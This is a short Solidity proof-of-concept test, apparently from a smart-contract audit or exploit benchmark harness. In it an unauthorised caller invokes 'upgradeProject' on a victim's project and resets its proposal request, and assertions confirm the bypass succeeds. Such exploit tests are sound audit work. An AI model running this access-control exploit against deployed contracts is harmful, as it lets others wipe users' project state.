// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project not reset");
    }
}
